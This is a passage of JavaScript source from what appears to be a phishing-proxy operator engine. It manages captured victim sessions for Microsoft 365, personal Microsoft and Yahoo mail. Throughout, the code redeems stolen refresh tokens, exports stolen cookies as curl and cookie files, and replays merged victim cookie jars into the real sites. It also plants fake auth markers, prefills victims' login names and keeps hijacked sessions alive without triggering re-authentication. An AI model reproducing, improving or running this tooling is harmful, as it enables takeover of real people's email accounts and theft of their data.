      credentials: creds,
      sessionArtefacts: sessions,
      // Warnings the operator needs to see before trusting the session.
      warnings: sessionWarnings(session, cookies),
      indicators: indicatorsFor(session.phishlet),
      latestCookies: latest,
      phishletInfo: phishlet ? {
        name: phishlet.name,
        baseDomain: phishlet.baseDomain,
        hosts: phishlet.hosts.map((h) => ({
          orig: h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain,
          phish: h.phish_sub ? `${h.phish_sub}.${phishlet.baseDomain}` : phishlet.baseDomain
        }))
      } : null
    };
  }

  // Redeem the newest captured refresh token for a fresh access token. A
  // rotated token is stored as a new capture, so a session keeps working after
  // the first call instead of burning the only token we had.
  async tokenFromRefresh(id, opts = {}) {
    const session = this.db.getSession(id);
    if (!session) throw new Error(`unknown session: ${id}`);
    const captured = (session.captures || [])
      .filter((c) => /refresh/i.test(String(c.name || '')))
      .sort((a, b) => (b.at || 0) - (a.at || 0))[0];
    if (!captured) throw new Error('no refresh token captured for this session');
    const result = await exchangeRefreshToken(captured.value, {
      tenant: opts.tenant,
      ...(this.tokenFetch ? { fetchImpl: this.tokenFetch } : {})
    });
    if (result.refreshToken && result.refreshToken !== captured.value) {
      this.db.addCapture({
        sessionId: id, kind: 'session', name: 'refresh_token',
        value: result.refreshToken, method: 'token', channel: 'exchange'
      });
    }
    return { ...result, capturedAt: captured.at || null };
  }

  exportSession(id, format) {
    const session = this.db.getSession(id);
    if (!session) throw new Error(`unknown session: ${id}`);
    const latest = this.db.latestCookies(id);
    const cookies = latest ? latest.cookies : [];
    const phishletDoc = this.loader.get(session.phishlet);
    const phishletYaml = phishletDoc ? {
      name: phishletDoc.name,
      targetDomain: phishletDoc.baseDomain
    } : null;

    const primary = this.primaryHost(session.phishlet);
    const targetUrl = `https://${primary}${this.httpsPort === 443 ? '' : `:${this.httpsPort}`}/`;

    if (format === 'cookies.txt') {
      return { format, filename: `session-${id.slice(0, 8)}-cookies.txt`, content: buildCookiesTxt(cookies, id) };
    }
    if (format === 'jar.js') {
      return { format, filename: `session-${id.slice(0, 8)}-cookies.js`, content: buildJarJs(cookies, id) };
    }
    if (format === 'curl') {
      return {
        format,
        filename: `session-${id.slice(0, 8)}.sh`,
        content: buildCurl(cookies, { url: targetUrl, method: 'GET' })
      };
    }
    if (format === 'json') {
      const payload = buildJsonExport({
        session,
        phishlet: phishletYaml,
        snapshot: latest,
        cookies,
        request: null
      });
      return { format, filename: `session-${id.slice(0, 8)}.json`, content: JSON.stringify(payload, null, 2) };
    }
    throw new Error(`unknown export format: ${format}`);
  }

  // Rows a replay was seeded from, nearest first. A replay row is tagged with
  // `replaySrc` pointing at the victim row; a replay OF a replay chains further.
  // Bounded and cycle-safe: old data points rows at each other.
  _replayChain(id) {
    const out = [];
    const seen = new Set([id]);
    let cur = id;
    for (let i = 0; i < 6; i++) {
      let next = '';
      try { next = (this.db.getMeta && this.db.getMeta('replaySrc:' + cur)) || ''; } catch (err) { next = ''; }
      if (!next || seen.has(next)) break;
      seen.add(next);
      out.push(String(next));
      cur = next;
    }
    return out;
  }

  // Every snapshot that describes this replay's account, newest first: the row's
  // own plus each source it was seeded from. Bounded by the chain walk.
  _familySnapshots(id, own) {
    const list = [];
    if (own) list.push(own);
    for (const src of this._replayChain(id)) {
      try {
        const s = this.db.latestCookies(src);
        if (s) list.push(s);
      } catch (err) { /* no source */ }
    }
    list.sort((a, b) => Number(b.at || 0) - Number(a.at || 0));
    return list;
  }

  // The cookie set a replay should actually plant. A replay row's own jar is NOT
  // a good copy of the capture: its upstream responses re-set only a subset and
  // both Yahoo and AAD delete cookies they do not recognise, so after a couple of
  // attempts the row carries a handful of app cookies while the victim row it was
  // seeded from still holds the full sign-in jar. Planting the thin copy parked
  // the operator on a sign-in page ("sometimes it does not replay") and the next
  // attempt inherited the even thinner jar (BUGS 31).
  //
  // So merge the family NEWEST first: every distinct (name, domain, path) is
  // taken from the freshest snapshot that has it, and names the newest layer lost
  // come back from the capture. AAD `esctx-<random>` context names are per
  // authorize, so only the newest layer that has any contributes them.
  _mergedCookies(id, own) {
    const layers = this._familySnapshots(id, own);
    const have = new Set();
    const out = [];
    const ctxLayer = layers.find((l) => (l.cookies || []).some((c) => c && /^esctx/i.test(c.name))) || null;
    for (const layer of layers) {
      for (const c of layer.cookies || []) {
        if (!c || !c.name) continue;
        if (/^esctx/i.test(c.name) && layer !== ctxLayer) continue;
        const key = `${c.name}\u0000${c.domain || ''}\u0000${c.path || '/'}`;
        if (have.has(key)) continue;
        have.add(key);
        out.push(c);
      }
      if (out.length >= 220) break;
    }
    return out;
  }

  // Prepare everything a replay needs (cookies re-scoped to the current apex,
  // stale/cascade/MSA leftovers stripped, OIDC markers ensured, target resolved).
  // Shared by the browser-tab live link and the isolated session browser.
  buildLiveContext(id, { drop = '' } = {}) {
    const session = this.db.getSession(id);
    if (!session) throw new Error(`unknown session: ${id}`);
    let latest = this.db.latestCookies(id);
    if (!latest && this.db.getMeta) {
      try {
        const src = this.db.getMeta('replaySrc:' + id);
        if (src) latest = this.db.latestCookies(src);
      } catch (err) { /* no source */ }
    }
    if (!latest) throw new Error('session has no cookie snapshot yet');
    // A Yahoo replay must carry the whole session trio: `A1` plus its signing
    // key `A1S` and `A3`. Rows that a replay itself minted hold only what the
    // sign-in page set - a handful of cookies, no `A1S`/`A3` - and planting
    // those lands the operator on the wrapper, which then answers
    // `invalid_cred`: the mailbox paints and is thrown out ("it signed me out").
    // Follow `replaySrc` back to the row that actually has the trio. Yahoo only;
    // the Microsoft path is unchanged.
    let jarId = id;
    if (session.phishlet === 'yahoo' && this.db.getMeta) {
      const hasTrio = (list) => {
        const arr = Array.isArray(list) ? list
          : (list && Array.isArray(list.cookies) ? list.cookies : []);
        return arr.some((c) => c && c.name === 'A1S') && arr.some((c) => c && c.name === 'A3');
      };
      if (!hasTrio(latest)) {
        let src = '';
        try { src = this.db.getMeta('replaySrc:' + id) || ''; } catch (err) { src = ''; }
        if (src && src !== id) {
          let up = null;
          try { up = this.db.latestCookies(src); } catch (err) { up = null; }
          if (hasTrio(up)) { latest = up; jarId = src; }
        }
      }
    }
    // Merge from the newest family snapshot (see _mergedCookies): a row can hold
    // a stale rotated cookie while a keepalive walk on the capture wrote a fresher
    // one, and planting the older value is exactly what logs the operator out.
    const layers = this._familySnapshots(jarId, latest);
    const baseCookies = this._mergedCookies(jarId, latest);
    // Staleness is judged on the freshest snapshot in the family.
    const newestAt = Number((layers[0] && layers[0].at) || 0);
    // Re-scope the captured jar to the CURRENT apex. A session captured under an
    // earlier base domain (the operator changed it) still carries that domain on
    // every cookie, and planting `Domain=<old>` onto `<new>` hosts means the
    // browser drops them and the live browser lands logged out. `__Host-` must
    // stay host-only (no Domain).
    const cookies = baseCookies.map((c) => ({
      ...c,
      domain: /^__Host-/.test(c.name) ? '' : (this.baseDomain || c.domain)
    }));
    // Realm separation. A capture belongs to the CONSUMER realm only when it came
    // through the personal phishlet, or when a Microsoft-lure jar has no AAD
    // session but does carry an MSA identity cookie (a personal user who logged
    // in on the work lure). Anything with ESTSAUTH - and any work capture with no
    // MSA marker at all - is the WORK realm and skips every consumer rule below.
    const isMicrosoft = String(session.phishlet).startsWith('microsoft');
    const consumerRealm = session.phishlet === 'microsoft-personal' ||
      (isMicrosoft &&
        !cookies.some((c) => /^ESTSAUTH/.test(c.name)) &&
        cookies.some((c) => /^(__Host-MSAAUTH|MSPAuth|MSPCID|MUID)/.test(c.name)));
    // A capture taken through the Copilot/Outlook-home-page (OHP) flow carries
    // `Cascade.*`, `Ohp*`, `ASLBSA*`, `CAS_PROGRAM`, `SSRUserType`, `OH.RNG`,
    // `CS` and per-request `.AspNetCore.*` nonce/correlation cookies. Those steer
    // OWA into the cascade `/cascadeauth/...silentauth?auth=MsaOnly` path, which
    // fails against the captured ESTSAUTH and lands on the marketing page. Drop
    // them for a replay; OWA regenerates what it needs.
    if (String(session.phishlet).startsWith('microsoft')) {
      const cascade = /^(Cascade\.|Ohp|ASLBSA|CAS_PROGRAM|SSRUserType|OH\.RNG|CS$)|\.AspNetCore\./;
      for (let i = cookies.length - 1; i >= 0; i--) if (cascade.test(cookies[i].name)) cookies.splice(i, 1);
    }
    // A merged/consumer capture can carry MSA cookies (`MSPAuth`, `MSPProf`,
    // `PPLState`, `JSHP/JSH`, `ANON`, `WLSSC`, `NAP`, `MSCC`, `OParams*`,
    // `SDIDC`, `__Host-MSAAUTHP`) alongside the AAD `ESTSAUTH`. OWA then takes
    // the MSA-only cascade path and lands on the marketing page. When the jar is
    // a WORK (AAD) session - i.e. it has `ESTSAUTH` - drop the MSA leftovers so
    // it settles on the captured account instead of a previous MSA login.
    if (isMicrosoft && cookies.some((c) => /^ESTSAUTH/.test(c.name))) {
      const msa = /^(MSP|PPLState$|JSHP?$|ANON$|WLSSC$|NAP$|MSCC$|OParams|SDIDC$|__Host-MSAAUTHP$|Cascade\.)/;
      for (let i = cookies.length - 1; i >= 0; i--) if (msa.test(cookies[i].name)) cookies.splice(i, 1);
    }
    // Consumer (MSA) replay: keep the MSA SESSION, drop only the per-authorize
    // flow context. `NAP`/`ANON`/`fpc`/`esctx*` belong to the context that
    // captured them and go stale in minutes; replayed later AAD reuses them
    // instead of minting its own and the password POST answers `contextID ...
    // did not have a matching cookie`. `MSPAuth`/`MSPProf`/
    // `__Host-MSAAUTH(P)` are the session itself - dropping them was what made
    // every consumer replay park on a sign-in page.
    if (consumerRealm) {
      const transient = /^(NAP|ANON|fpc|x-ms-gateway-slice|stsservicecookie)$|^esctx/;
      if (!drop.split(',').includes('keepctx')) {
        for (let i = cookies.length - 1; i >= 0; i--) if (transient.test(cookies[i].name)) cookies.splice(i, 1);
      }
      // Diagnostic: strip the identity set to degrade a replay to a plain sign-in
      // (identifier typed by hand) - for when a session is suspected dead.
      if (drop.split(',').includes('identity')) {
        const ident = /^__Host-MSAAUTHP?$|^(MSPAuth|MSPProf|MSPCID|MUID|PPLState|JSHP?|WLSSC|SDIDC|MSCC|OParams1?|UC|ClientId)$/;
        for (let i = cookies.length - 1; i >= 0; i--) if (ident.test(cookies[i].name)) cookies.splice(i, 1);
      }
      // A dead session pair renders the account picker, whose tile POST is the
      // fragile leg - so drop it when the capture is older than MSA's lifetime,
      // or when the cookie itself says it has expired. Keep the identity cookies
      // either way so the front still knows who to prefill.
      const age = Date.now() - newestAt;
      const dead = age > STALE_REPLAY_MS;
      const expired = (c) => Number(c.expires) > 0 && Number(c.expires) < Date.now();
      for (let i = cookies.length - 1; i >= 0; i--) {
        const c = cookies[i];
        if (!/^__Host-MSAAUTH/.test(c.name) && !/^(MSPAuth|MSPProf)$/.test(c.name)) continue;
        if (dead || expired(c)) cookies.splice(i, 1);
      }
    }
    // The modern OWA app picks its auth path from the presence of two cookies:
    // with `OIDC`/`OWAAppIdType` it runs the OIDC/common silent flow (which works
    // off the captured ESTSAUTH); without them it falls into the cascade
    // (`/cascadeauth/...silentauth?auth=MsaOnly`) path, which fails and lands on
    // the marketing page. A capture taken on a non-OWA page (e.g. the account
    // picker) lacks them, so plant the two constants for a microsoft replay.
    if (isMicrosoft) {
      const have = new Set(cookies.map((c) => c.name));
      for (const [name, value] of [['OIDC', '1'], ['OWAAppIdType', 'Exchange']]) {
        if (have.has(name)) continue;
        cookies.push({
          name, value, domain: this.baseDomain || '', path: '/', secure: true,
          httpOnly: false, sameSite: 'None', expires: null, maxAge: null,
          origHost: 'outlook.cloud.microsoft', phishHost: session.host || ''
        });
      }
    }
    const primary = this.primaryHost(session.phishlet);
    // A lure token is what makes the cloak's referrer gate pass on the first
    // hit; without it the live browser gets the 404 decoy. One stable lure per
    // phishlet, reused.
    const lure = this.liveLure(session.phishlet);
    const port = this.httpsPort === 443 ? '' : `:${this.httpsPort}`;
    // Prefer the phishlet's `live_target` (an app URL): the login-host root
    // drags the whole M365 portal -> m365 -> Copilot chain, whose client MSAL
    // bootstrap re-auths in a loop, while an app happy with the SSO cookie
    // settles at once. `appTarget` is kept even when the consumer branch below
    // retargets the front: the app origin is where the cold start has to happen.
    const appTarget = this.liveTarget(session.phishlet);
    let target = appTarget || { host: primary, path: '/' };
    // Host that owns the host-only `__Host-MSAAUTH(P)` cookies, so the injector is
    // served from there and the browser stores them where the front reads them.
    // (A `__Host-` cookie cannot carry a Domain, so serving it from the AAD host
    // leaves the MSA front without a session - the sign-in page.)
    let cookieHost = '';
    console.log('[realm] ' + String(id).slice(0, 8) + ' ' + session.phishlet + ' consumer=' + consumerRealm + ' planted=' + cookies.map((c) => c.name).join(','));
    if (consumerRealm) {
      // A consumer jar goes to the MSA front's authorize, not AAD and not the
      // app. Two reasons:
      //  * the app's own authorize (scope=outlook…/.default) makes AAD compose
      //    an MSA context and render the account picker / password view, whose
      //    POST is the fragile leg; the live front silently redeems the planted
      //    session into a code (this is exactly the hop the app itself makes
      //    after a login, and it settles in the mailbox).
      //  * `__Host-MSAAUTH(P)` is host-only and only ever belongs on
      //    `login.live.com`; an AAD-origin landing can never carry it.
      const compiled = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === session.phishlet);
      const landing = compiled && compiled.hosts && compiled.hosts[0] && compiled.hosts[0].landing;
      if (landing) target = { host: primary, path: landing };
      const front = (compiled && compiled.hosts || []).find((h) => h.landing === '/login.srf');
      if (front && front.phish_sub && landing) {
        const qs = landing.includes('?') ? landing.slice(landing.indexOf('?') + 1) : '';
        target = {
          host: `${front.phish_sub}.${this.baseDomain}`,
          path: '/oauth20_authorize.srf' + (qs ? '?' + qs : '')
        };
      }
      if (front && front.phish_sub && cookies.some((c) => /^__Host-MSAAUTH/.test(c.name))) {
        cookieHost = `${front.phish_sub}.${this.baseDomain}`;
      }
    }
    let targetUrl = `https://${target.host}${port}${target.path}${target.path.includes('?') ? '&' : '?'}l=${lure}`;
    // Prefill the account for a consumer replay: a live session silent-auths and
    // never shows it, but a stale one falls back to the sign-in page and the
    // operator only has to type the password.
    if (consumerRealm) {
      const who = this.loginName(id);
      if (who) targetUrl += '&login_hint=' + encodeURIComponent(who);
    }
    // Diagnostic: the plain MSA sign-in page instead of a silent authorize.
    if (drop.split(',').includes('live')) {
      const mine = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === session.phishlet);
      const front = (mine && mine.hosts || []).find((h) => h.landing === '/login.srf');
      if (front && front.phish_sub) targetUrl = `https://${front.phish_sub}.${this.baseDomain}${port}/login.srf?l=${lure}`;
    }
    // Bind the replay browser to THIS session. The URL injector does this for
    // pasted links, but the isolated browser plants the jar directly and used to
    // arrive without a sid - so every replay opened a brand-new creds-less row
    // (cluttering the list) and OWA's per-session service calls looked foreign.
    const sidName = this.proxy
      ? this.proxy.sessionCookieName((this.proxy.phishlets || []).find((p) => p.name === session.phishlet) || { name: session.phishlet })
      : '__sable_sid';
    cookies.push({
      name: sidName, value: id, domain: this.baseDomain || '', path: '/',
      secure: true, httpOnly: true, sameSite: 'Lax', expires: null, maxAge: null
    });
    // Host that owns the app origin - the landing the SSO eventually reaches.
    // The replay's reset hands this origin a cold-start nonce (see export.js).
    const appOrigin = appTarget ? `https://${appTarget.host}${port}` : '';
    return { session, cookies, target, targetUrl, cookieCount: cookies.length, consumer: consumerRealm, cookieHost, appOrigin };
  }

  // ------------------------------------------------------------ origin replay
  //
  // Replay straight into the real site instead of our own proxy: no rewrite, no
  // shims, no 401 healer, native compose/send. `buildLiveContext` already does
  // the realm filtering, cascade stripping and OIDC markers, so the only work
  // here is putting every cookie back on the scope it was captured on and
  // resolving the real navigation URL.
  //
  // The wrapper is not replaced: `secret target` per session, and the operator
  // keeps it for "what did the victim see" and for a jar that will not take.

  // Real host behind one of our phish hosts (`login.<apex>` -> the AAD front).
  originHostOf(phishHost, compiled) {
    const map = compiled && compiled.hostMap;
    const host = String(phishHost || '').toLowerCase();
    if (!map || !host) return '';
    for (const [orig, phish] of map.exact || []) {
      if (String(phish).toLowerCase() === host) return String(orig).toLowerCase();
    }
    for (const e of map.entries || []) {
      if (String(e.phish).toLowerCase() === host) return String(e.orig).toLowerCase();
    }
    if (this.baseDomain && host.endsWith(`.${this.baseDomain}`)) {
      // Anything else we serve is a drift prefix on the phishlet's own primary
      // host; the origin behind it is the one the phishlet declares.
      const first = compiled && compiled.hosts && compiled.hosts[0];
      return String((first && (first.orig_sub ? `${first.orig_sub}.${first.domain}` : first.domain)) || '').toLowerCase();
    }
    return '';
  }

  originTarget(session, compiled) {
    // `live_target` is already an ORIGIN host + path (it is mapped to a phish
    // host only for the wrapper), so it is the best first navigation.
    const live = compiled && compiled.liveTarget;
    if (live) {
      const slash = live.indexOf('/');
      return {
        host: (slash === -1 ? live : live.slice(0, slash)).toLowerCase(),
        path: slash === -1 ? '/' : live.slice(slash)
      };
    }
    const host = this.originHostOf(session.host, compiled)
      || (compiled && compiled.hosts && compiled.hosts[0]
        && `${compiled.hosts[0].orig_sub ? compiled.hosts[0].orig_sub + '.' : ''}${compiled.hosts[0].domain}`);
    return { host: String(host || '').toLowerCase(), path: '/' };
  }

  // Everything an origin replay needs, or a throw that says why it cannot run.
  buildOriginContext(id) {
    const ctx = this.buildLiveContext(id);
    const session = ctx.session;
    const compiled = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === session.phishlet);
    // Where the app itself would land (also the onAppDomain yardstick).
    const app = this.originTarget(session, compiled);
    // A consumer jar must not boot the app cold: outlook.cloud.microsoft then
    // composes its own authorize on the work-only `organizations` tenant and
    // paints the account picker. buildLiveContext already retargeted this to the
    // MSA front's authorize (the exact hop the app makes after a real login), so
    // put that same hop back on its original host - the planted MSPAuth then
    // silent-auths into a code.
    let target = app;
    if (ctx.consumer && ctx.target && ctx.target.path) {
      const real = this.originHostOf(ctx.target.host, compiled);
      if (real) target = { host: real, path: ctx.target.path };
    }
    if (!target.host) throw new Error('phishlet has no upstream host to replay into');

    const cookies = [];
    let dropped = 0;
    for (const c of ctx.cookies) {
      // Our own session cookie means nothing to Microsoft; attribution moves to
      // the BitM record (the replay row) instead.
      if (/^__sable_/.test(c.name)) continue;
      const placement = originPlacement(c, { baseDomain: this.baseDomain, replayHosts: compiled && compiled.replayHosts });
      if (!placement) { dropped++; continue; }
      cookies.push(placement);
    }
    if (!cookies.length) {
      throw new Error('jar has no original scope to plant (captured before origDomain) - use the wrapper replay');
    }
    // How many of those the first page will actually see, and how many the jar
    // carries for hosts we never visit (reported, not fatal).
    const appDomain = app.host.split('.').slice(-2).join('.');
    const onTarget = cookies.filter((c) => {
      const h = placementHost(c);
      return h === target.host || (h && target.host.endsWith(`.${h}`));
    }).length;
    let url = `https://${target.host}${target.path}`;
    if (ctx.consumer) {
      const who = this.loginName(id);
      if (who) url += (url.includes('?') ? '&' : '?') + 'login_hint=' + encodeURIComponent(who);
    }
    console.log(`[origin] ${String(id).slice(0, 8)} ${session.phishlet} -> ${target.host} plant=${cookies.length} onTarget=${onTarget} dropped=${dropped}`);
    return {
      session,
      cookies,
      dropped,
      onTarget,
      onAppDomain: cookies.filter((c) => {
        const h = placementHost(c);
        return h && (h === appDomain || h.endsWith(`.${appDomain}`));
      }).length,
      url,
      host: target.host,
      baseDomain: this.baseDomain,
      // The captured UA is not cosmetic: a mismatch invalidates the session on
      // the first request. Empty means the browser default is used.
      userAgent: String(session.user_agent || '')
    };
  }

  // Username for an automatic identifier step on a replay boot.
  loginName(id) {
    try {
      if (!this.db || !this.db.usernameFor) return '';
      const upn = this.db.usernameFor(id);
      if (upn) return upn;
      const src = this.db.getMeta && this.db.getMeta('replaySrc:' + id);
      return src ? (this.db.usernameFor(src) || '') : '';
    } catch (err) { return ''; }
  }

  // `open: false` only mints the link (Copy link): the operator pastes it into a
  // specific browser container, so the jar lands in that container instead of the
  // default one. Those links also get a longer window - switching windows and
  // pasting takes far longer than a click-through open.
  async openLiveSession(id, { open = true, ttlMs, drop = '' } = {}) {
    const { session, cookies, target, targetUrl, cookieCount, consumer, cookieHost, appOrigin } = this.buildLiveContext(id, { drop });
    const token = this.live.register({
      cookies,
      targetUrl,
      phishHost: target.host,
      cookieHost,
      appOrigin,
      ttlMs,
      consumer,
      // Proxy session-cookie binding for this replay; cleared on serve so a
      // browser that replayed before does not re-bind to the older session.
      sidName: this.proxy
        ? this.proxy.sessionCookieName((this.proxy.phishlets || []).find((p) => p.name === session.phishlet) || { name: session.phishlet })
        : '__sable_sid',
      sidDomain: this.baseDomain || '',
      sourceId: session.id
    });
    const url = this.live.url(token);
    this.emit('log', { type: 'open-live', sessionId: id, url, target: targetUrl, open });
    this.replayedSessions.add(id);
    this.replayAt.set(id, Date.now());
    if (this.replayAt.size > 5000) this.replayAt.delete(this.replayAt.keys().next().value);
    if (open) await this.openExternal(url);
    return { url, target: targetUrl, cookieCount, expiresInMs: ttlMs || this.live.ttlMs };
  }

  // Has this operator already replayed the session through the live injector?
  hasBeenReplayed(id) {
    return this.replayedSessions.has(id);
  }

  // A copied link is pasted by hand into a container, so it outlives the
  // click-through window (which operators often raise).
  static COPY_LINK_TTL_MS = 15 * 60 * 1000;

  mintLiveLink(id) {
    return this.openLiveSession(id, { open: false, ttlMs: Engine.COPY_LINK_TTL_MS });
  }

  // Wipe a session's stored cookies (jars in memory + snapshots + cookie rows).
  // The session and its credentials stay, so it can still be replayed later
  // after a fresh capture.
  clearSessionCookies(id) {
    const session = this.db.getSession(id);
    if (!session) throw new Error(`unknown session: ${id}`);
    const res = this.db.clearCookies(id);
    if (this.proxy) {
      this.proxy.jars.drop(id);
      if (this.proxy.jarSigs) this.proxy.jarSigs.delete(id);
    }
    return { id, ...res };
  }

  clearAllCookies() {
    const ids = this.db.listSessions({ limit: 100000, offset: 0 }).map((s) => s.id);
    let snapshots = 0;
    let captures = 0;
    for (const id of ids) {
      const r = this.clearSessionCookies(id);
      snapshots += r.snapshots;
      captures += r.captures;
    }
    return { sessions: ids.length, snapshots, captures };
  }

  // Newest snapshot for a replay row, falling back to the row it was seeded
  // from, with the family merged (see _mergedCookies). Shared by resync and the
  // "does this jar need a walk?" check, so a row whose own jar thinned out is
  // still walked and topped up from the capture instead of a handful of app
  // cookies.
  _jarSnapshot(id) {
    let latest = this.db.latestCookies(id);
    if ((!latest || !Array.isArray(latest.cookies) || !latest.cookies.length) && this.db.getMeta) {
      try {
        const src = this.db.getMeta('replaySrc:' + id);
        if (src) latest = this.db.latestCookies(src);
      } catch (err) { /* no source */ }
    }
    if (!latest) return latest || null;
    return { ...latest, cookies: this._mergedCookies ? this._mergedCookies(id, latest) : latest.cookies };
  }

  // Walk upstream only when the browser-held ESTSAUTH is missing or close to
  // running out. A healthy jar is re-planted without touching Microsoft.
  jarNeedsRefresh(id) {
    const latest = this._jarSnapshot(id);
    const cookies = latest && Array.isArray(latest.cookies) ? latest.cookies : [];
    // Yahoo authenticates on `A1` and rotates the whole `A1`/`A1S`/`A3` trio on
    // every walk, so a walk while the mailbox is open lands the operator on the
    // sign-in page ("it loads then signs me out"). A recent replay therefore
    // suppresses the walk completely, and otherwise the decision is A1's own
    // expiry - never the Microsoft pair, which a Yahoo jar does not carry, so
    // the old check read every Yahoo session as permanently due and walked it on
    // each tick. Microsoft keeps the exact behaviour below.
    let phishlet = '';
    try { phishlet = (this.db.getSession(id) || {}).phishlet || ''; } catch (err) { phishlet = ''; }
    if (phishlet === 'yahoo') {
      const quiet = this.yahooQuietMs || 20 * 60e3;
      if (Date.now() - (this.replayAt.get(id) || 0) < quiet) return false;
      const has = (n) => cookies.some((c) => c && c.name === n);
      if (!has('A1') || !has('A1S') || !has('A3')) return true;
      const cutoff = Date.now() + (this.resyncRefreshAtMs || 4 * 3600e3);
      return !cookies.filter((c) => c && c.name === 'A1').some((c) => {
        const exp = Number.isFinite(Number(c.expires)) ? Number(c.expires) : Date.parse(c.expires || '');
        return Number.isFinite(exp) && exp > cutoff;
      });
    }
    const auth = cookies.filter((c) => c && (/^ESTSAUTH([_-]|$)/.test(c.name) || c.name === 'MSPAuth'));
    if (!auth.length) return true;
    const cutoff = Date.now() + (this.resyncRefreshAtMs || 4 * 3600e3);
    for (const c of auth) {
      const exp = Number.isFinite(Number(c.expires)) ? Number(c.expires) : Date.parse(c.expires || '');
      if (Number.isFinite(exp) && exp > cutoff) return false;
    }
    return true;
  }

  // Build `Set-Cookie` strings from the session's CURRENT jar for `host`, so a
  // replayed tab can be topped up in place. Host-only cookies (and `__Host-`)
  // only go back to the host they came from; domain cookies can be set from any
  // host under the apex. Values are the snapshot's, expiries re-planted with the
  // same floor/horizon the live injector uses, so a near-expired nonce does not
  // log the operator out. Auth cookies go first and the batch is size-capped so
  // a giant jar can never break the response header limit.
  resyncCookies(id, host) {
    const latest = this._jarSnapshot(id);
    if (!latest || !Array.isArray(latest.cookies)) return [];
    const session = this.db.getSession(id);
    if (!session) return [];
    host = String(host || '').replace(/:\d+$/, '');
    const compiled = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === session.phishlet);
    const hostScope = Boolean(compiled && compiled.hostCookieScope);
    const base = this.baseDomain || '';
    const out = [];
    const seen = new Set();
    let bytes = 0;
    const rank = (c) => (/^(ESTSAUTH|MSPAuth)/.test(c.name) ? 0 : 1);
    const list = [...latest.cookies].sort((a, b) => rank(a) - rank(b));
    for (const c of list) {
      if (!c || !c.name || !c.value || seen.has(c.name)) continue;
      if (/^__sable_/.test(c.name)) continue;
      if (out.length >= 32 || bytes >= 24 * 1024) break;
      const isAuth = rank(c) === 0;
      if (!isAuth && String(c.value).length > 6144) continue;
      const dom = String(c.domain || '');
      const hostOnly = !dom || hostScope || /^__Host-/.test(c.name);
      if (hostOnly) {
        if (c.phishHost && c.phishHost !== host) continue;
      } else if (base && dom !== base && !host.endsWith(`.${dom}`)) {
        continue;
      }
      seen.add(c.name);
      const path = /^__Host-/.test(c.name) ? '/' : (c.path || '/');
      const parts = [`${c.name}=${c.value}`, `Path=${path}`];
      if (!hostOnly && dom) parts.push(`Domain=${dom}`);
      const sameSite = String(c.sameSite || '');
      if (c.secure !== false || /^none$/i.test(sameSite)) parts.push('Secure');
      if (c.httpOnly) parts.push('HttpOnly');
      if (sameSite) parts.push(`SameSite=${c.sameSite}`);
      const exp = this.live && this.live.expiryMs ? this.live.expiryMs(c) : Date.now() + 30 * 60e3;
      parts.push(`Expires=${new Date(exp).toUTCString()}`);
      const raw = this.proxy.persistCookie(parts.join('; '));
      bytes += raw.length;
      out.push(raw);
    }
    return out;
  }

  // Keep a jar warm, so Microsoft keeps sliding ESTSAUTH/ESTSAUTHPERSISTENT
  // instead of the capture dying on its own clock. One server-side hit through
  // our own proxy: the app's target loads, upstream re-issues its cookies, and
  // the relay snapshots them back into the session. The browser expiry
  // (`persistMs`) is then only a safety net, not the lifetime of the jar.
  //
  // Runs from the VPS, which is also the IP Microsoft already saw for this
  // session (the victim came through the proxy), so no geo/IP re-auth.
  async refreshSession(id) {
    const { cookies, targetUrl } = this.buildLiveContext(id);
    const jar = new Map();
    for (const c of cookies) if (c && c.name) jar.set(c.name, c.value);
    // The proxy maps a request to its session by this cookie, and the name is
    // per-phishlet (`__sable_sid_<phishlet>`). Without it the keepalive hit would
    // open a BRAND NEW session and refresh nothing.
    const session = this.db.getSession(id);
    const compiled = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === session.phishlet);
    const sidName = this.proxy ? this.proxy.sessionCookieName(compiled || { name: session.phishlet }) : '__sable_sid';
    for (const n of [...jar.keys()]) if (n.startsWith('__sable_sid')) jar.delete(n);
    jar.set(sidName, id);

    // Incoming request cookies are not re-stored by the relay, so without this
    // the first keepalive hop would rebuild the session's jar from that one
    // response (a single ClientId) and the following replay would plant a
    // one-cookie jar. Seed the jar from the capture first.
    const liveJar = this.proxy && this.proxy.jars ? this.proxy.jars.get(id) : null;
    if (liveJar) {
      for (const c of cookies) {
        if (!c || !c.name) continue;
        const parts = [`${c.name}=${c.value}`, `Path=${c.path || '/'}`];
        // Re-store on the ORIGINAL domain when we still know it. `domain` is our
        // apex (the rewrite collapsed it), so seeding from it would overwrite
        // `origDomain` with the apex on every keepalive and destroy the scope a
        // real-site replay needs. `__Host-` never carries one.
        const scope = /^__Host-/.test(c.name) ? ''
          : (c.origDomain && c.origDomain !== this.baseDomain ? c.origDomain : c.domain);
        if (scope) parts.push(`Domain=${scope}`);
        if (c.secure !== false) parts.push('Secure');
        if (c.httpOnly) parts.push('HttpOnly');
        if (c.sameSite) parts.push(`SameSite=${c.sameSite}`);
        try { liveJar.store(parts.join('; '), { baseDomain: compiled && compiled.baseDomain, origHost: c.origHost, phishHost: c.phishHost, hostCookieScope: compiled && compiled.hostCookieScope }); } catch (err) { /* keep going */ }
      }
    }
    const before = new Set((this._jarSnapshot(id) || { cookies: [] }).cookies.map((c) => c.name));

    let status = 0;
    let url = targetUrl;
    for (let hop = 0; hop <= 4; hop++) {
      const res = await this.requestOnce(url, jar);
      status = res.status;
      for (const raw of res.setCookie) {
        const pair = String(raw).split(';')[0];
        const eq = pair.indexOf('=');
        if (eq < 1) continue;
        const name = pair.slice(0, eq).trim();
        const value = pair.slice(eq + 1);
        if (/max-age=0/i.test(raw) || /expires=thu, 01 jan 1970/i.test(raw)) jar.delete(name);
        else jar.set(name, value);
      }
      const loc = res.headers.location;
      if (res.status < 300 || res.status >= 400 || !loc) break;
      try { url = new URL(loc, url).href; } catch (err) { break; }
    }
    // The relay snapshots on its own; this only reports whether anything moved.
    const after = (this._jarSnapshot(id) || { cookies: [] }).cookies.map((c) => c.name);
    return { ok: status > 0 && status < 400, status, added: after.filter((n) => !before.has(n)).length, at: Date.now() };
  }

  // A refresh that keeps failing is the highest-value signal in the system: the
  // session is dying on Microsoft's clock and nothing else says so. Alert on the
  // third consecutive failure and every tenth after, and record it on the row so
  // the drawer shows it too.
